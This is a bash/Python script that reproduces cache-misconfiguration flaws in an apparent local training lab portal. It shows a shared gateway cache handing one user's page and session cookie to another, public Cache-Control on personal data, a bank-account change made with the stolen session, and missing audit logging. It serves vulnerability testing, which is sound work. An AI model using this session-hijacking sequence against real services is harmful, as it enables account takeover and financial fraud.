#!/usr/bin/env bash
# main（脆弱構成）で、キャッシュ設定の誤りによる「画面と接続情報の入れ替わり」を再現する。
# 期待どおりに再現できなかった時点で終了コード 1 で止まる（偽の成功を出さない）。
set -euo pipefail

cd "$(dirname "$0")/.."
PORT="${LAB_PORT:-22180}"
BASE_URL="http://127.0.0.1:${PORT}"

TMP_DIR="$(mktemp -d)"
trap 'rm -rf "$TMP_DIR"' EXIT

cat > "$TMP_DIR/labhttp.py" <<'PY'
import http.client, json, urllib.parse

def request(base, method, path, cookies=None, json_body=None):
    u = urllib.parse.urlsplit(base)
    conn = http.client.HTTPConnection(u.hostname, u.port, timeout=5)
    headers = {}
    if cookies:
        headers["Cookie"] = "; ".join(f"{k}={v}" for k, v in cookies.items())
    data = None
    if json_body is not None:
        data = json.dumps(json_body).encode("utf-8")
        headers["Content-Type"] = "application/json"
    conn.request(method, path, body=data, headers=headers)
    r = conn.getresponse()
    body = r.read().decode("utf-8", "replace")
    hdrs = r.getheaders()
    conn.close()
    return r.status, hdrs, body

def header_values(hdrs, name):
    return [v for k, v in hdrs if k.lower() == name.lower()]

def cookie_from(hdrs, cname):
    for v in header_values(hdrs, "Set-Cookie"):
        first = v.split(";", 1)[0]
        k, _, val = first.partition("=")
        if k.strip() == cname:
            return val.strip().strip('"')
    return None
PY

echo "=== [0] Waiting for service readiness (${BASE_URL}/ready) ==="
ready_ok=0
for _ in $(seq 1 30); do
  resp="$(curl -fsS -m 2 "${BASE_URL}/ready" 2>/dev/null || true)"
  if echo "$resp" | python3 -c 'import sys,json; d=json.load(sys.stdin); sys.exit(0 if d.get("service")=="jusnity-session-portal-lab" and d.get("accounts_seeded")==3 else 1)' 2>/dev/null; then
    ready_ok=1
    break
  fi
  sleep 1
done
if [[ "$ready_ok" -ne 1 ]]; then
  echo "ERROR: jusnity-session-portal-lab did not become ready on ${BASE_URL} (another service on this port?)" >&2
  exit 1
fi

pre_events="$(docker compose exec -T db psql -U postgres -d lab_portal -t -A -c "SELECT count(*) FROM security_events;")"
if ! [[ "$pre_events" =~ ^[0-9]+$ ]]; then
  echo "ERROR: could not read security_events count (got '${pre_events}')" >&2
  exit 1
fi

echo "=== [1] Gateway cache: another user's page and session cookie are served from the shared cache ==="
python3 - "$BASE_URL" "$TMP_DIR" <<'PY'
import json, pathlib, secrets, sys
sys.path.insert(0, sys.argv[2])
from labhttp import request, header_values, cookie_from

base, tmp = sys.argv[1], pathlib.Path(sys.argv[2])
nonce = secrets.token_hex(6)
dev_t, dev_h = secrets.token_urlsafe(18), secrets.token_urlsafe(18)

def login(login_id, password, dev):
    st, h, b = request(base, "POST", "/auth/login", {"lab_device": dev}, {"login_id": login_id, "password": password})
    tok = cookie_from(h, "lab_session")
    if st != 200 or not tok:
        sys.exit(f"FAIL: login {login_id} status={st} body={b[:200]}")
    return tok

tok_t = login("taro", "demo-pass-taro", dev_t)
tok_h = login("hanako", "demo-pass-hanako", dev_h)

# 山田 太郎 が先にマイページを開く（このときゲートウェイが応答を URL だけの鍵で保存する）
st, h, b = request(base, "GET", f"/mypage?v={nonce}", {"lab_session": tok_t, "lab_device": dev_t})
if st != 200 or "山田 太郎" not in b:
    sys.exit(f"FAIL: taro could not open own mypage (status={st})")

# 続いて 佐藤 花子 が自分の Cookie で同じ URL を開く
st, h, b = request(base, "GET", f"/mypage?v={nonce}", {"lab_session": tok_h, "lab_device": dev_h})
leaked_tok = cookie_from(h, "lab_session")
cache = header_values(h, "X-Lab-Cache")
if st != 200 or "山田 太郎" not in b or "佐藤 花子" in b or "0000011" not in b:
    sys.exit(f"FAIL: expected hanako to receive taro's cached mypage (status={st}, cache={cache})")
if cache != ["HIT"]:
    sys.exit(f"FAIL: expected X-Lab-Cache HIT, got {cache}")
if leaked_tok != tok_t:
    sys.exit("FAIL: expected the cached Set-Cookie to hand taro's session token to hanako")
print(f"REPRODUCED [1a]: hanako opened /mypage with her own cookie but got taro's page (X-Lab-Cache={cache[0]}) and taro's lab_session cookie.")

# 未ログインの利用者にも、直前の利用者の JSON が返る
st, h, b = request(base, "GET", f"/api/me?v={nonce}", {"lab_session": tok_t, "lab_device": dev_t})
if st != 200 or "taro.yamada@example.invalid" not in b:
    sys.exit(f"FAIL: taro could not read own /api/me (status={st})")
st, h, b = request(base, "GET", f"/api/me?v={nonce}")
if st != 200 or "taro.yamada@example.invalid" not in b or "090-0000-0011" not in b:
    sys.exit(f"FAIL: expected anonymous request to receive taro's cached /api/me (status={st})")
print("REPRODUCED [1b]: an anonymous request to /api/me received taro's email, phone and bank account from the cache.")

(tmp / "state.json").write_text(json.dumps({"tok_t": tok_t, "leaked_tok": leaked_tok, "dev_h": dev_h}), encoding="utf-8")
PY

echo "=== [2] Application headers: personal responses allow shared caching ==="
docker compose exec -T app python3 - <<'PY'
import json, secrets, sys, urllib.request

dev = secrets.token_urlsafe(18)
req = urllib.request.Request("http://127.0.0.1:8000/auth/login", method="POST",
                             data=json.dumps({"login_id": "taro", "password": "demo-pass-taro"}).encode(),
                             headers={"Content-Type": "application/json", "Cookie": f"lab_device={dev}"})
with urllib.request.urlopen(req, timeout=5) as r:
    tok = None
    for v in r.headers.get_all("Set-Cookie") or []:
        k, _, val = v.split(";", 1)[0].partition("=")
        if k.strip() == "lab_session":
            tok = val.strip()
if not tok:
    sys.exit("FAIL: direct login did not return lab_session")
req = urllib.request.Request("http://127.0.0.1:8000/api/me", headers={"Cookie": f"lab_session={tok}; lab_device={dev}"})
with urllib.request.urlopen(req, timeout=5) as r:
    cc = (r.headers.get("Cache-Control") or "").lower()
if "public" not in cc or "no-store" in cc:
    sys.exit(f"FAIL: expected public Cache-Control on /api/me in vulnerable main, got '{cc}'")
print(f"REPRODUCED [2]: the app itself marks /api/me as '{cc}' (shared caches may store it).")
PY

echo "=== [3] Operation with the swapped session: bank account changed without re-authentication ==="
new_acct="9$(python3 -c 'import secrets; print(f"{secrets.randbelow(10**6):06d}")')"
python3 - "$BASE_URL" "$TMP_DIR" "$new_acct" <<'PY'
import json, pathlib, sys
sys.path.insert(0, sys.argv[2])
from labhttp import request

base, tmp, new_acct = sys.argv[1], pathlib.Path(sys.argv[2]), sys.argv[3]
s = json.loads((tmp / "state.json").read_text(encoding="utf-8"))
# 佐藤 花子 の端末（dev_h）が、キャッシュ経由で受け取った 山田 太郎 のセッション Cookie を使う
st, h, b = request(base, "POST", "/api/me/bank", {"lab_session": s["leaked_tok"], "lab_device": s["dev_h"]},
                   {"bank_name": "サンプル銀行", "branch_name": "サンプル区支店", "account_number": new_acct})
if st != 200:
    sys.exit(f"FAIL: expected bank update with swapped session to succeed on vulnerable main, got {st} {b[:200]}")
print("REPRODUCED [3a]: POST /api/me/bank with the swapped session and no password returned 200.")
PY
taro_row="$(docker compose exec -T db psql -U postgres -d lab_portal -t -A -c "SELECT row_to_json(a)::text FROM lab_accounts a WHERE login_id = 'taro';")"
if [[ "$taro_row" != *"\"${new_acct}\""* ]]; then
  echo "FAIL: taro's bank account was not changed to ${new_acct} (row=${taro_row})" >&2
  exit 1
fi
echo "REPRODUCED [3b]: taro's bank account number in DB is now ${new_acct} (changed from another device, no re-authentication)."

echo "=== [4] Monitoring: a session used from a different device is neither detected nor recorded ==="
python3 - "$BASE_URL" "$TMP_DIR" <<'PY'
import secrets, sys
sys.path.insert(0, sys.argv[2])
from labhttp import request, cookie_from

base = sys.argv[1]
dev1, dev2 = secrets.token_urlsafe(18), secrets.token_urlsafe(18)
st, h, b = request(base, "POST", "/auth/login", {"lab_device": dev1}, {"login_id": "ichiro", "password": "demo-pass-ichiro"})
tok = cookie_from(h, "lab_session")
if st != 200 or not tok:
    sys.exit(f"FAIL: ichiro login failed ({st})")
st, h, b = request(base, "POST", "/api/me/email", {"lab_session": tok, "lab_device": dev2}, {"email": "ichiro.suzuki@example.invalid"})
if st != 200:
    sys.exit(f"FAIL: expected request from another device to be accepted on vulnerable main, got {st}")
print("REPRODUCED [4a]: ichiro's session was accepted from a different lab_device without any check.")
PY
post_events="$(docker compose exec -T db psql -U postgres -d lab_portal -t -A -c "SELECT count(*) FROM security_events;")"
if [[ "$post_events" != "$pre_events" ]]; then
  echo "FAIL: expected no new security_events on vulnerable main (pre=${pre_events}, post=${post_events})" >&2
  exit 1
fi
echo "REPRODUCED [4b]: security_events new rows = 0 (sensitive changes and the device mismatch left no trace)."
echo "ALL VULNERABILITY REPRODUCTION CHECKS PASSED"
